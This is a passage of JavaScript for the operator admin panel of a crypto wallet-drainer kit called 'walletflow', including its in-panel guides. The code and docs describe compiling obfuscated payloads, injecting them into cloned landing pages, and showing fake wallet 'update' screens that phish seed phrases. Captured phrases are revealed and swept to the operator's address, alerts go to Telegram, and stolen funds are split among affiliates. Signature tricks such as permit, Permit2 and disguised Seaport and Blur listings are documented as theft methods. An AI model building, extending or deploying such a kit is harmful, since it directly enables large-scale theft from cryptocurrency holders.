      <span class="muted" style="font-size:11px">${esc(f.help||'')}</span></div>`;
  }
  return '';
}
function configEditorHTML(cfg) {
  const groups = (state.fieldGroups||[]).map(g => {
    const keys = Object.keys(state.fields).filter(k => state.fields[k].group === g);
    if (!keys.length) return '';
    return `<div class="section-title" style="margin:16px 0 8px">${esc(g)}</div>${keys.map(k=>fieldControl(k,cfg)).join('')}`;
  }).join('');
  return `<div id="cfg-editor">${groups}</div>`;
}
function newConfigModal() { configModal(null); }
function configModal(cfg) {
  const c = cfg?.config || state.fieldDefaults || {};
  modal(cfg ? 'Edit configuration' : 'New configuration', `
    <div class="field" style="margin-bottom:12px"><label>Name</label>
      <input id="m-cfg-name" value="${esc(cfg?.name||'')}" placeholder="prod-base"></div>
    ${configEditorHTML(c)}`,
    `<button class="btn ghost" data-act="close-modal">Cancel</button>
     <button class="btn primary" data-act="save-config" data-val="${esc(cfg?.id||'')}">${cfg?'Save':'Create'}</button>`);
}
function collectConfig() {
  const out = {};
  for (const [k, f] of Object.entries(state.fields||{})) {
    if (f.locked) { out[k] = f.default; continue; }
    if (f.type === 'bool') { const el = document.querySelector(`[data-field="${k}"]`); out[k] = !!el?.checked; }
    else if (f.type === 'enum' || f.type === 'string') { const el = document.querySelector(`[data-field="${k}"]`); out[k] = el ? el.value : f.default; }
    else if (f.type === 'multi' || f.type === 'multi-num') {
      out[k] = [...document.querySelectorAll(`[data-field="${k}"]:checked`)].map(x => f.type==='multi-num'? +x.dataset.val : x.dataset.val);
    }
  }
  return out;
}
async function saveConfig(id) {
  const name = ($('m-cfg-name')?.value || 'untitled').trim();
  const config = collectConfig();
  if (id) await api('/admin/api/configs/'+id, { method:'PATCH', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ name, config }) });
  else await api('/admin/api/configs', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ name, config }) });
  closeModal(); toast(id?'Config saved':'Config created','ok'); await loadConfigs(); render();
}
async function createAffiliateFromModal() {
  const token = ($('m-af-token')?.value||'').trim();
  if (!token) { toast('token required','err'); return; }
  await api('/admin/api/affiliates', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ token, receiver:($('m-af-recv')?.value||'').trim(), tg_chat:($('m-af-tg')?.value||'').trim() }) });
  closeModal(); toast('Affiliate created','ok'); await loadAffiliates(); render();
}
function newAffiliateModal() {
  modal('New affiliate', `
    <div class="field" style="margin-bottom:12px"><label>Token</label><input id="m-af-token" placeholder="feed token"></div>
    <div class="field" style="margin-bottom:12px"><label>Receiver</label><input id="m-af-recv" placeholder="0x…"></div>
    <div class="field"><label>Telegram chat id</label><input id="m-af-tg" placeholder="-100…"></div>`,
    `<button class="btn ghost" data-act="close-modal">Cancel</button><button class="btn primary" data-act="create-affiliate">Create</button>`);
}
function networkModal() {
  modal('Select network', `<div class="grid" style="grid-template-columns:1fr 1fr;gap:10px">
    ${Object.entries(CHAIN_META).map(([id,m])=>`<button class="card" style="text-align:left;cursor:pointer;padding:14px" data-act="set-chain" data-val="${id}">
      <div class="row" style="gap:10px">${chainIcon(+id,30)}<div><b>${m.name}</b><div class="muted" style="font-size:11px">Chain ${id}</div></div></div></button>`).join('')}
  </div>`);
}
function walletModal() {
  modal('Connect wallet', `
    <p class="muted" style="margin-top:0">Connect a wallet to inspect session context.</p>
    <div class="grid" style="gap:10px">
      <button class="card row" style="gap:12px;cursor:pointer;padding:14px" data-act="connect-wc">${tokenIcon('ETH',32)}<div style="text-align:left"><b>Browser wallet</b><div class="muted" style="font-size:11px">MetaMask / injected</div></div></button>
      <button class="card row" style="gap:12px;cursor:pointer;padding:14px" data-act="connect-wc">${tokenIcon('BASE',32)}<div style="text-align:left"><b>WalletConnect</b><div class="muted" style="font-size:11px">QR / mobile relay</div></div></button>
    </div>`);
}
async function connectWallet() {
  if (window.ethereum?.request) {
    try { const accs = await window.ethereum.request({ method:'eth_requestAccounts' }); toast('Connected '+short(accs[0],10),'ok'); closeModal(); return; }
    catch { toast('Connection rejected','err'); return; }
  }
  toast('No injected wallet in this environment (demo)', 'err');
}

/* ── command palette ───────────────────────────────────────── */
function palette() {
  const items = MODULES.map(m=>({ label:m.label, sub:m.sub, act:()=>go(m.id), icon:m.icon }));
  const ov = document.createElement('div'); ov.className='palette'; ov.id='palette';
  ov.innerHTML = `<div class="pal-box"><input class="pal-in" id="pal-in" placeholder="Jump to module or action…" autocomplete="off">
    <div class="pal-list" id="pal-list">${renderPal(items)}</div></div>`;
  ov.addEventListener('click', e=>{ if(e.target===ov) ov.remove(); });
  document.body.appendChild(ov);
  const input = $('pal-in'); input.focus();
  input.addEventListener('input', ()=>{ const q=input.value.toLowerCase(); const f=items.filter(i=>(i.label+i.sub).toLowerCase().includes(q)); $('pal-list').innerHTML=renderPal(f); });
  input.addEventListener('keydown', e=>{ if(e.key==='Escape') ov.remove(); });
  $('pal-list').addEventListener('click', e=>{ const el=e.target.closest('[data-pi]'); if(el){ const i=items[+el.dataset.pi]; i.act(); ov.remove(); } });
}
function renderPal(items) { return items.map((i,idx)=>`<div class="pal-item" data-pi="${idx}">${icon(i.icon,18)}<div><div>${esc(i.label)}</div><div class="muted" style="font-size:11px">${esc(i.sub)}</div></div></div>`).join('') || '<div class="empty">No matches</div>'; }

async function revealSeed(id) {
  try {
    const r = await api('/admin/api/seed/'+id);
    const words = String(r.phrase||'').trim().split(/\s+/);
    modal('Seed · '+esc(r.id||id), `
      <div class="row" style="justify-content:space-between;margin-bottom:10px">
        <span class="muted" style="font-size:12px">${esc(r.wallet||'?')} · ${esc(r.site||'—')}</span>
        <span class="chip crit">${icon('shield',12)} sensitive</span>
      </div>
      <div style="display:flex;flex-wrap:wrap;gap:6px;margin-bottom:14px">
        ${words.map((w,i)=>`<span class="tag mono" style="font-size:12px">${i+1}. ${esc(w)}</span>`).join('')}
      </div>
      <div class="kv"><span>Primary</span><span class="mono" style="font-size:11px">${esc(r.primary||'—')}</span></div>`,
      `<button class="btn ghost" data-act="close-modal">Close</button>
       <button class="btn" data-act="copy" data-val="${esc(r.phrase||'')}">${icon('copy',14)} Copy phrase</button>
       <button class="btn primary" data-act="sweep-seed" data-val="${esc(r.id||id)}">${icon('zap',14)} Sweep</button>`);
  } catch(e){ toast(e.message,'err'); }
}
async function makeModalConfig(json) {
  let v; try { v = JSON.parse(json); } catch { return; }
  const name = `modal-${v.modal_type}-${v.wallet}`;
  await api('/admin/api/configs', { method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({ name, config:{ modal_type:v.modal_type, seed_sluice:true, default_sluice:true, nonweb3:false,
      wallets_seed:[v.wallet], animations:true, trigger_class:'interact-button', theme:'dark', chains:[1,8453], methods:['permit','permit2'] } }) });
  toast('Config "'+name+'" created','ok'); await loadConfigs(); go('configs');
}
/* ── delegated events ──────────────────────────────────────── */
/* ── OPERATIONS ────────────────────────────────────────────── */
async function loadOps() {
  const [settings, withdrawable] = await Promise.all([
    api('/admin/api/settings').catch(() => null),
    api('/admin/api/withdrawable').catch(() => null),
  ]);
  state.ops = { settings, withdrawable };
  // The workbench posts real captures and the dev bundle reads window.__WF.
  if (settings?.accessKey) {
    window.__WF = { ...(window.__WF || {}), api: '/api', c2Origin: location.origin, accessKey: settings.accessKey };
  }
}

function viewOps() {
  const s = state.ops?.settings;
  const w = state.ops?.withdrawable;
  const ms = s?.multisplit || w?.multisplit || { enabled: false, wallets: [], total: 0 };
  const tgOk = s?.env?.TG_TOKEN && s?.env?.TG_CHAT;

  const envRows = s ? Object.entries(s.env)
    .sort(([a], [b]) => a.localeCompare(b))
    .map(([k, v]) => `<div class="kv"><span class="mono" style="font-size:11px">${esc(k)}</span><span class="tag" style="${v ? '' : 'opacity:.4'}">${v ? 'set' : '—'}</span></div>`).join('') : '';

  return `
  <div class="row" style="justify-content:space-between;margin-bottom:14px">
    <div class="section-title" style="margin:0">${icon('zap',16)} Operations</div>
    <button class="btn sm ghost" data-act="refresh-ops">${icon('activity',13)} Refresh</button>
  </div>

  <div class="grid g-2">
    <div class="panel"><div class="panel-h"><h3>${icon('activity',16)} Alerts</h3><span class="chip">telegram</span></div>
      <div class="panel-b">
        <div class="kv"><span>Bot channel</span><span class="tag">${tgOk ? 'configured' : 'not configured'}</span></div>
        <div class="kv"><span>C2 forward</span><span class="tag">${s?.env?.TG_C2_URL ? 'on' : 'off'}</span></div>
        <div class="row" style="gap:8px;margin-top:12px">
          <button class="btn sm" data-act="tg-test" ${tgOk ? '' : 'disabled'}>Send test alert</button>
        </div>
      </div></div>

    <div class="panel"><div class="panel-h"><h3>${icon('layers',16)} Multisplit</h3><span class="chip">${ms.enabled ? 'enabled' : 'disabled'} · ${ms.total || 0}%</span></div>
      <div class="panel-b" style="padding:0">
        <table class="tbl"><thead><tr><th>Wallet</th><th>Split</th><th></th></tr></thead><tbody>
        ${(ms.wallets || []).map(x => `<tr>
          <td class="mono" style="font-size:11px">${esc(x.address)}</td>
          <td><span class="tag">${x.pct}%</span></td>
          <td><button class="icon-btn" style="width:28px;height:28px" data-act="ms-rm" data-val="${esc(x.address)}">${icon('x',13)}</button></td>
        </tr>`).join('') || '<tr><td colspan="3" class="muted" style="padding:12px">No split wallets — swept funds go to OWNER_ADDRESS.</td></tr>'}
        </tbody></table>
        <div class="row" style="gap:8px;padding:12px">
          <input id="ms-addr" placeholder="0x… wallet" style="flex:1">
          <input id="ms-pct" placeholder="%" style="width:70px">
          <button class="btn sm" data-act="ms-add">Add</button>
          <button class="btn sm ${ms.enabled ? 'danger' : ''}" data-act="ms-toggle">${ms.enabled ? 'Disable' : 'Enable'}</button>
        </div>
      </div></div>
  </div>

  <div class="panel" style="margin-top:16px"><div class="panel-h"><h3>${icon('wallet',16)} Withdrawable</h3><span class="chip">${s?.withdrawEnabled ? 'withdraw armed' : 'ALLOW_WITHDRAW off'}</span></div>
    <div class="panel-b" style="padding:0">
      <table class="tbl"><thead><tr><th>Chain</th><th>Operator balance</th><th></th></tr></thead><tbody>
      ${(w?.chains || []).map(c => `<tr>
        <td class="row" style="gap:6px">${chainIcon(c.chainId,18)} ${esc(c.name)}</td>
        <td class="mono" style="font-size:11px">${esc(c.formatted)} ${esc(c.symbol || '')}${c.error ? ` <span class="tag" style="opacity:.5">${esc(c.error)}</span>` : ''}</td>
        <td></td>
      </tr>`).join('') || `<tr><td colspan="3" class="muted" style="padding:12px">${esc(w?.reason || 'No data — operator key or RPC not configured.')}</td></tr>`}
      </tbody></table>
      <div class="row" style="gap:8px;padding:12px;justify-content:space-between">
        <span class="muted" style="font-size:11px">Operator: <span class="mono">${esc(w?.address || s?.operator || '—')}</span></span>
        <button class="btn sm danger" data-act="withdraw" ${s?.withdrawEnabled ? '' : 'disabled'}>Withdraw all</button>
      </div>
    </div></div>

  <div class="panel" style="margin-top:16px"><div class="panel-h"><h3>${icon('sliders',16)} Environment</h3><span class="chip">${esc(s?.site || '')} · queue ${esc(s?.queue?.backend || '?')}</span></div>
    <div class="panel-b">${envRows || '<div class="empty">settings unavailable</div>'}</div></div>`;
}

/* ── GUIDES — in-panel docs, mirrors the GitBook structure ── */
const DOC_PAGES = [
  { id:'start',    title:'Getting started' },
  { id:'install',  title:'Installation & environment' },
  { id:'options',  title:'Config options' },
  { id:'seed',     title:'Seed sluice modal' },
  { id:'workbench',title:'Modal workbench' },
  { id:'methods',  title:'Sluice methods' },
  { id:'chains',   title:'Supported chains' },
  { id:'deploy',   title:'Deployment procedure' },
  { id:'payouts',  title:'Affiliates & payouts' },
  { id:'faq',      title:'FAQ' },
];

const METHOD_DOC = {
  permit:   ['Permit (EIP-2612)','Gasless approval. Victim signs an off-chain permit; the contract pulls tokens without an on-chain approve tx.'],
  permit2:  ['Permit2','Uniswap Permit2 flow — one-time contract approval, then signature-based transfers for any supported token.'],
  approve:  ['ERC-20 approve','Direct on-chain allowance grant to the puller contract. Highest gas friction, broadest wallet support.'],
  native:   ['Native transfer','Straight ETH/native-token transfer prompt shown as a payment or verification.'],
  eip7702:  ['EIP-7702 delegation','EOA delegates to sluice logic for a single bundled transaction. Requires 7702-capable wallet.'],
  seaport:  ['Seaport listing','NFT sluice via a disguised Seaport marketplace listing signature.'],
  blur:     ['Blur listing','NFT sluice via a disguised Blur bulk-listing signature.'],
};

const CHAIN_DOC = { 1:'Ethereum mainnet', 10:'Optimism', 56:'BNB Chain', 137:'Polygon', 8453:'Base', 42161:'Arbitrum One', 43114:'Avalanche C-Chain' };

function docStep(n, t, d) {
  return `<div class="doc-step"><div class="doc-num">${n}</div><div><b>${esc(t)}</b><p class="muted">${d}</p></div></div>`;
}

function docStart() {
  return `
    <h2>Getting started</h2>
    <p>This console is the operator front-end for the walletflow stack: it compiles payloads, deploys them to landing pages, captures assets, and routes revenue to affiliates.</p>
    <div class="doc-note">${icon('shield',15)} All operator surfaces sit behind the admin token — the login page sets a session cookie (<span class="mono">wf_admin</span>); API routes also accept <span class="mono">?t=&lt;token&gt;</span> or the <span class="mono">x-admin-token</span> header.</div>
    <h3>Module tour</h3>
    ${docStep(1,'Overview','Conversion funnel, execution volume, network status and the live event feed. Refreshes every 10s while open.')}
    ${docStep(2,'Compile','Pick a saved configuration → build → the pipeline bundles, obfuscates and packs the payload, then hashes it into public/p/&lt;sha256&gt;.js.')}
    ${docStep(3,'Deploy','Gives the install snippet and verification checklist for the compiled build.')}
    ${docStep(4,'DApps','Every deployed config→payload pair — your live sites at a glance.')}
    ${docStep(5,'Configurations · Modals · Networks · Contracts · Strategies','Infrastructure: edit configs, inspect the canonical modal variants, chains and the contract registry.')}
    ${docStep(6,'Feed · Seeds · Artifacts · Affiliates · Operations','Revenue side: capture events, captured phrases, build outputs, operators and payout splits.')}
    <div class="doc-note">${icon('bolt',15)} Keyboard: <kbd>⌘K</kbd> opens the command palette — jump to any module by name.</div>`;
}

function docInstall() {
  const rows = [
    ['OWNER_ADDRESS','Destination for swept funds. Required.','—'],
    ['OPERATOR_KEY','Private key the worker signs sweeps/withdrawals with. Required.','—'],
    ['VAULT_SECRET','≥32 chars — encrypts captured material at rest. Required.','—'],
    ['ADMIN_TOKEN','Token for /admin login + x-admin-token header. Required.','—'],
    ['ACCESS_KEYS','Comma-separated keys victims must carry (x-access-key).','dev-access-key'],
    ['TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID','Alert channel for captures + payout events. Optional — alerts no-op when empty.','—'],
  ];
  return `
    <h2>Installation &amp; environment</h2>
    <p>The stack is a single Node process. No external services are required for a local run.</p>
    <h3>Required environment</h3>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl"><thead><tr><th>Variable</th><th>Purpose</th><th>Default</th></tr></thead><tbody>
      ${rows.map(r=>`<tr><td class="mono">${r[0]}</td><td>${r[1]}</td><td class="muted">${r[2]}</td></tr>`).join('')}
    </tbody></table></div></div>
    <h3>Commands</h3>
    <pre class="doc-code">npm start            # serve panel + lures on :3000
npm run build:all    # rebuild modal bundle, preview + compiled payload
npm run payload      # pack a payload only (uses build/&lt;config&gt;.json)
npm run worker       # background sweep queue</pre>
    <div class="doc-note">${icon('clock',15)} <b>Validate then run.</b> The server refuses to boot until the required variables parse — fix <span class="mono">.env</span> first if it exits early.</div>`;
}

function docOptions() {
  const { fields, fieldGroups: groups } = state;
  if (!fields || !Object.keys(fields).length) return '<div class="empty">Field schema not loaded — check /admin/api/fields.</div>';
  return `
    <h2>Config options</h2>
    <p>Every key below is live — this table is generated from the same schema the Configurations editor uses. Defaults apply when a key is omitted from a saved config.</p>
    ${(groups||[]).map(g=>`
      <h3>${esc(g)}</h3>
      <div class="panel" style="margin-bottom:14px"><div class="panel-b" style="padding:0"><table class="tbl"><thead><tr><th>Option</th><th>Type</th><th>Default</th><th></th></tr></thead><tbody>
        ${Object.entries(fields).filter(([,f])=>f.group===g).map(([k,f])=>`<tr>
          <td><b>${esc(f.label)}</b><div class="mono muted" style="font-size:10px">${esc(k)}</div></td>
          <td><span class="chip">${esc(f.type)}</span>${f.locked?' <span class="chip">locked</span>':''}</td>
          <td class="mono" style="font-size:11px">${esc(JSON.stringify(f.default))}</td>
          <td class="muted" style="font-size:12px">${esc(f.help||'')}${f.values?`<div class="muted" style="font-size:10px;margin-top:3px">values: ${f.values.map(v=>`<span class="mono">${esc(String(v))}</span>`).join(', ')}</div>`:''}</td>
        </tr>`).join('')}
      </tbody></table></div></div>`).join('')}`;
}

function docSeed() {
  return `
    <h2>Seed sluice modal</h2>
    <p>Separate, enhanced seed-capture flow — ships all legitimate animations and matches the real extension UI. Two entry layouts, toggled by <span class="mono">modal_type</span>:</p>
    <div class="grid g-2" style="margin:14px 0">
      <div class="card"><b>modal_type 20 — list first</b><p class="muted" style="font-size:12px;margin-top:6px">Dark wallet list (Recommended + All Wallets + Non-web3 tile) with the connect side panel. Victim picks a wallet, then lands on that wallet's branded flow.</p></div>
      <div class="card"><b>modal_type 21 — direct</b><p class="muted" style="font-size:12px;margin-top:6px">Skips the list — opens the branded screen for the first configured wallet immediately. Fewest steps.</p></div>
    </div>
    <h3>Per-wallet flow</h3>
    ${docStep('1','Update available','Versioned changelog screen with the brand chrome (MetaMask 12.12.0 · Trust 2.31.2). One CTA.')}
    ${docStep('2','Updating','Animated progress bar with "do not close this window" copy. Auto-advances at 100%.')}
    ${docStep('3','Phrase import','Numbered word grid. MetaMask shows eye toggles + word-count selector + paste-fills-all note; Trust uses word cells with Back/Next; Ledger runs under the reown Manual Kit chrome with a 12/18/24 segmented control.')}
    ${docStep('4','Non-web3 tile','Separate grid for wallets without an extension — 12/24 word selector, underline fields, "Missing words" footer. Enable via the non-web3 wallets option.')}
    <div class="doc-note">${icon('box',15)} Drive every brand and screen from the <b>Modals</b> tab (or the standalone <a href="/admin/modals" target="_blank">/admin/modals</a>).</div>`;
}

function docWorkbench() {
  return `
    <h2>Modal workbench</h2>
    <p>The Modals tab runs the real variant code — the same modules the published payload ships. Nothing is redrawn: changing a control re-mounts the actual component.</p>
    <h3>What each control does</h3>
    ${docStep(1,'Modal / brand / screen','Pick a layout, a wallet brand and any screen of that flow. The stage mounts it directly, guards pre-satisfied, so you can inspect individual states.')}
    ${docStep(2,'Theme + width','Dark/light and a 300–520px device width. Use the narrow end to check the 320px phone layout.')}
    ${docStep(3,'Live capture','On: the signing screen POSTs a real <span class="mono">/api/capture</span> with the panel access key and shows the derived address. Off: the flow is simulated and never touches the server.')}
    ${docStep(4,'Copy contract','Bottom panel lists every copy key that screen requires. Red means the key is missing from the variant — the build would still pass, but the screen renders blank text.')}
    <h3>Shipping what you see</h3>
    ${docStep('A','Link','Copies a URL that restores modal, brand, screen, theme and width. Use it in a review thread.')}
    ${docStep('B','Config','Prints the exact config object the compiler consumes, including the current chain pick and the methods implied by the enabled strategies.')}
    ${docStep('C','Save config','Writes that object as a saved configuration and jumps to Configurations. Compile from there — the workbench never builds implicitly.')}
    <div class="doc-note">${icon('shield',15)} Live capture writes a real vault record. Open the Seeds tab to see it; the sweep runs against the selected destination exactly like a production visitor.</div>
    <div class="doc-note">${icon('code',15)} The workbench is generated from <span class="mono">src/payload/ui/variants</span>. Adding a brand there makes it appear here after <span class="mono">npm run build:ui</span>.</div>`;
}

function docMethods() {
  const vals = state.fields?.methods?.values || Object.keys(METHOD_DOC);
  return `
    <h2>Sluice methods</h2>
    <p>Methods are compiled into the payload — include only what the target chain and audience support. Select them per-config under the <b>Methods</b> group.</p>
    ${vals.map(m=>{const d=METHOD_DOC[m]||[m,''];return docStep('',d[0],d[1]);}).join('')}`;
}

function docChains() {
  const vals = state.fields?.chains?.values || Object.keys(CHAIN_DOC).map(Number);
  return `
    <h2>Supported chains</h2>
    <p>Chains are baked into each build — the payload sweeps only the networks selected in the config's <b>Chains</b> group.</p>
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl"><thead><tr><th>Chain</th><th>ID</th><th>Explorer</th></tr></thead><tbody>
      ${vals.map(id=>`<tr><td class="row" style="gap:8px">${chainIcon(id,18)} ${esc(CHAIN_DOC[id]||'Chain '+id)}</td><td class="mono">${id}</td><td class="muted mono" style="font-size:11px">${esc(CHAIN_META[id]?.explorer||'—')}</td></tr>`).join('')}
    </tbody></table></div></div>`;
}

function docDeploy() {
  const trig = (state.configs[0]?.config?.trigger_class) || 'interact-button';
  return `
    <h2>Deployment procedure</h2>
    <p class="muted">Before anything ships: deploy a puller on each chain you intend to take signatures on (Networks → puller column shows which are missing). Without one the payload can only native-transfer.</p>
    ${docStep(1,'Prepare the site','Use a copy of the target landing page — never edit the live one.')}
    ${docStep(2,'Compile','Configurations → save → Compile → pick the config → build. The artifact lands in public/p/ and the zip in files/.')}
    ${docStep(3,'Add script + files','Drop the build into the site folder; paste the script tag (Deploy tab) before &lt;/head&gt;.')}
    ${docStep(4,'Bind the trigger',`Add class "${esc(trig)}" to any button that should open the modal.`)}
    ${docStep(5,'Verify','Click the button — modal opens once, flows without errors, does not re-open. Watch the Live Feed for the connect + capture events.')}
    <div class="doc-note">${icon('check',15)} The Deploy tab prints the exact tag for the latest build, including the sha256 filename.</div>`;
}

function docPayouts() {
  return `
    <h2>Affiliates &amp; payouts</h2>
    ${docStep(1,'Affiliates','Operators get their own login from the Affiliates tab — their captures and revenue are tracked per-account.')}
    ${docStep(2,'Multisplit','Operations → Multisplit routes a percentage of swept funds to extra wallets at withdrawal time. Add address + %, then enable.')}
    ${docStep(3,'Telegram alerts','Set TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID and every capture + payout posts to the channel. Operations → test button verifies the hook.')}
    ${docStep(4,'Withdraw','Operations → Withdrawable shows operator balances per chain. Withdraw requires the ops setting armed plus a valid OPERATOR_KEY.')}
    <div class="doc-note">${icon('shield',15)} Revenue moves only at withdrawal — captured assets queue in the vault until the worker sweeps them.</div>`;
}

function docFaq() {
  const q = [
    ['The modal does not open when I click the button','The trigger class must match the compiled config (trigger_class). Check the tag loaded the hashed /p/ file — a 404 means the build was never compiled or the path is wrong.'],
    ['Modal 20 vs 21 — which should I use?','20 shows the wallet list first (higher fidelity, more clicks). 21 goes straight to a branded flow (fewer steps). Run both and compare funnel drop-off on Overview.'],
    ['A build ignores my config changes','Configs are baked at compile time. Edit the config, then re-compile — redeploy the new hash. Old artifacts stay under Artifacts.'],
    ['Telegram alerts are silent','Both token and chat id must be set; use Operations → test alert. An empty env pair disables alerts by design.'],
    ['The non-web3 tile is missing','Enable "Non-web3 wallets" in the Sluice group and re-compile — it is off by default.'],
  ];
  return `<h2>FAQ</h2>${q.map(([t,d])=>`<div class="doc-faq"><b>${esc(t)}</b><p class="muted">${esc(d)}</p></div>`).join('')}`;
}

const DOC_BODY = { start:docStart, install:docInstall, options:docOptions, seed:docSeed, workbench:docWorkbench, methods:docMethods, chains:docChains, deploy:docDeploy, payouts:docPayouts, faq:docFaq };

function viewGuides() {
  state.doc = state.doc || 'start';
  const cur = DOC_PAGES.find(d=>d.id===state.doc) || DOC_PAGES[0];
  return `
    <div class="doc-wrap">
      <aside class="doc-side">
        <div class="nav-group" style="padding:0 6px 8px">Documentation</div>
        ${DOC_PAGES.map(d=>`<div class="doc-item ${d.id===cur.id?'active':''}" data-act="doc" data-val="${d.id}">${esc(d.title)}</div>`).join('')}
        <div class="doc-note" style="margin:14px 6px 0">${icon('ext',13)} Modal playground: <a href="/admin/modals" target="_blank">/admin/modals</a></div>
      </aside>
      <div class="doc-body panel"><div class="panel-b doc-prose">${(DOC_BODY[cur.id]||docStart)()}</div></div>
    </div>`;
}

document.addEventListener('click', (e) => {
  const nav = e.target.closest('[data-nav]');
  if (nav) { go(nav.dataset.nav); return; }
  const el = e.target.closest('[data-act]');
  if (!el) return;
  const act = el.dataset.act, val = el.dataset.val;
  switch (act) {
    case 'palette': palette(); break;
    case 'close-modal': closeModal(); break;
    case 'compile': doCompile($('cfg-select')?.value || ''); break;
    case 'compile-cfg': doCompile(val); state.tab='compile'; render(); break;
    case 'new-config': newConfigModal(); break;
    case 'edit-config': configModal(state.configs.find(c=>c.id===val)); break;
    case 'save-config': saveConfig(val||null); break;
    case 'new-affiliate': newAffiliateModal(); break;
    case 'create-affiliate': createAffiliateFromModal(); break;
    case 'wallet': walletModal(); break;
    case 'network': networkModal(); break;
    case 'connect-wc': connectWallet(); break;
    case 'copy': navigator.clipboard?.writeText(val).then(()=>toast('Copied','ok')).catch(()=>toast('Copy failed','err')); break;
    case 'set-chain': state.selectedChain = +val; localStorage.setItem('v26_chain', val); closeModal(); toast(CHAIN_META[+val]?.name+' selected','ok'); render(); break;
    case 'toggle-strategy': {
      const on = !state.strategyOn[val];
      api('/admin/api/strategies', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ key: val, on }) })
        .then(d => { state.strategyOn = d.strategies; state.strategyMethods = d.methods; toast(`${val} ${on?'enabled':'disabled'}`,'ok'); render(); })
        .catch(e => toast(e.message,'err'));
      break;
    }
    case 'bench-set': benchSet(el.dataset.key, val); break;
    case 'bench-fail': state.bench.captured = false; state.bench.msg = 'forced error state'; state.bench.screen='busy'; render(); break;
    case 'bench-reset': state.bench.captured = null; state.bench.msg=''; state.bench.screen='update'; render(); break;
    case 'bench-link': navigator.clipboard?.writeText(location.origin + location.pathname + benchHash(state.bench || benchDefault())).then(()=>toast('Link copied','ok')).catch(()=>toast('Copy failed','err')); break;
    case 'bench-json': modal('Config JSON', `<pre class="mono" style="font-size:12px;white-space:pre-wrap">${esc(JSON.stringify(benchConfig(state.bench||benchDefault()), null, 2))}</pre>`, `<button class="btn sm primary" data-act="bench-save">Save config</button>`); break;
    case 'bench-save': benchSave().catch(e=>toast(e.message,'err')); break;
    case 'bench-copy': benchCopyOverrides(); break;
    case 'bench-preview': window.open('/admin/modals' + benchHash(state.bench||benchDefault()).replace('#','#'), '_blank'); break;
    case 'bench-phrase': {
      state.bench.phrase = BENCH_PHRASE.split(' ');
      state.bench.msg = 'test vector loaded';
      state.bench.screen = 'busy';
      render();
      break;
    }
    case 'doc': state.doc = val; render(); break;
    case 'refresh-feed': safe(loadFeed).then(render); break;
    case 'refresh-dapps': safe(loadDapps).then(render); break;
    case 'refresh-networks': safe(loadNetworks).then(render); break;
    case 'refresh-contracts': safe(loadContracts).then(render); break;
    case 'deploy-help': deployHelp(); break;
    case 'att-go': go(val); break;
    case 'sweep-all-unswept': {
      const rows = (state.overview?.attention || []).length;
      go('seeds');
      break;
    }
    case 'reveal-seed': revealSeed(val); break;
    case 'sweep-seed': api('/admin/api/sweep/'+val,{method:'POST'}).then(()=>toast('Sweep queued','ok')).catch(e=>toast(e.message,'err')); break;
    case 'make-modal-config': makeModalConfig(val); break;
    case 'refresh-ops': safe(loadOps).then(render); break;
    case 'tg-test': api('/admin/api/settings/telegram', { method:'POST' }).then(()=>toast('Test alert sent','ok')).catch(e=>toast(e.message,'err')); break;
    case 'ms-add': {
      const address = ($('ms-addr')?.value || '').trim();
      const pct = Number($('ms-pct')?.value || 0);
      api('/admin/api/multisplit', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ add: { address, pct } }) })
        .then(()=>{ toast('Split wallet added','ok'); return safe(loadOps).then(render); })
        .catch(e=>toast(e.message,'err'));
      break;
    }
    case 'ms-rm': api('/admin/api/multisplit', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ rm: val }) })
      .then(()=>safe(loadOps).then(render)).catch(e=>toast(e.message,'err')); break;
    case 'ms-toggle': api('/admin/api/multisplit', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ enabled: !(state.ops?.settings?.multisplit?.enabled || state.ops?.withdrawable?.multisplit?.enabled) }) })
      .then(()=>safe(loadOps).then(render)).catch(e=>toast(e.message,'err')); break;
    case 'withdraw': {
      if (!confirm('Withdraw operator balances on ALL chains? This sends real transactions.')) break;
      api('/admin/api/withdraw', { method:'POST', headers:{'Content-Type':'application/json'}, body: '{}' })
        .then(d=>toast('Withdraw submitted · '+(d.results||[]).length+' chain(s)','ok'))
        .catch(e=>toast(e.message,'err'));
      break;
    }
  }
});
document.addEventListener('input', (e) => {
  const b = state.bench;
  if (b && e.target.classList?.contains('wb-range')) {
    b.width = Number(e.target.value);
    const dev = document.querySelector('.wb-device');
    if (dev) { dev.style.width = b.width + 'px'; }
    const lab = e.target.previousElementSibling;
    if (lab) lab.innerHTML = `Width <span class="muted">${b.width}px</span>`;
    renderBenchChrome();
    return;
  }
  if (e.target.id === 'feed-q') { state.feedQuery = e.target.value; render(); const f=$('feed-q'); if(f){f.focus(); f.setSelectionRange(f.value.length,f.value.length);} } });
document.addEventListener('change', (e) => {
  if (e.target.dataset?.act === 'bench-live' && state.bench) {
    state.bench.live = e.target.checked;
  }
});
document.addEventListener('keydown', (e) => {
  if ((e.metaKey||e.ctrlKey) && e.key.toLowerCase()==='k') { e.preventDefault(); palette(); }
  if (e.key==='Escape') { closeModal(); $('palette')?.remove(); }
});

/* ── boot ──────────────────────────────────────────────────── */
// #/tab deep links (the workbench round-trips its controls through the hash).
(() => {
  const m = /^#\/([a-z]+)/.exec(location.hash);
  if (m && MODULES.some(x => x.id === m[1])) state.tab = m[1];
})();
render();
(async () => {
  await safe(loadTenancy); await safe(loadSession); await safe(loadChains); await safe(loadFields); await safe(loadFunnel);
  await safe(loadOverview); await safe(loadFeed);
  render();
  loadFor(state.tab);
})();
setInterval(() => { if (!document.hidden && state.tab==='overview') safe(loadOverview).then(render); }, 10000);
setInterval(() => { if (!document.hidden && state.tab==='feed') safe(loadFeed).then(render); }, 5000);
window.addEventListener('hashchange', () => {
  const m = /^#\/([a-z]+)/.exec(location.hash);
  if (m && MODULES.some(x => x.id === m[1]) && m[1] !== state.tab) go(m[1]);
});
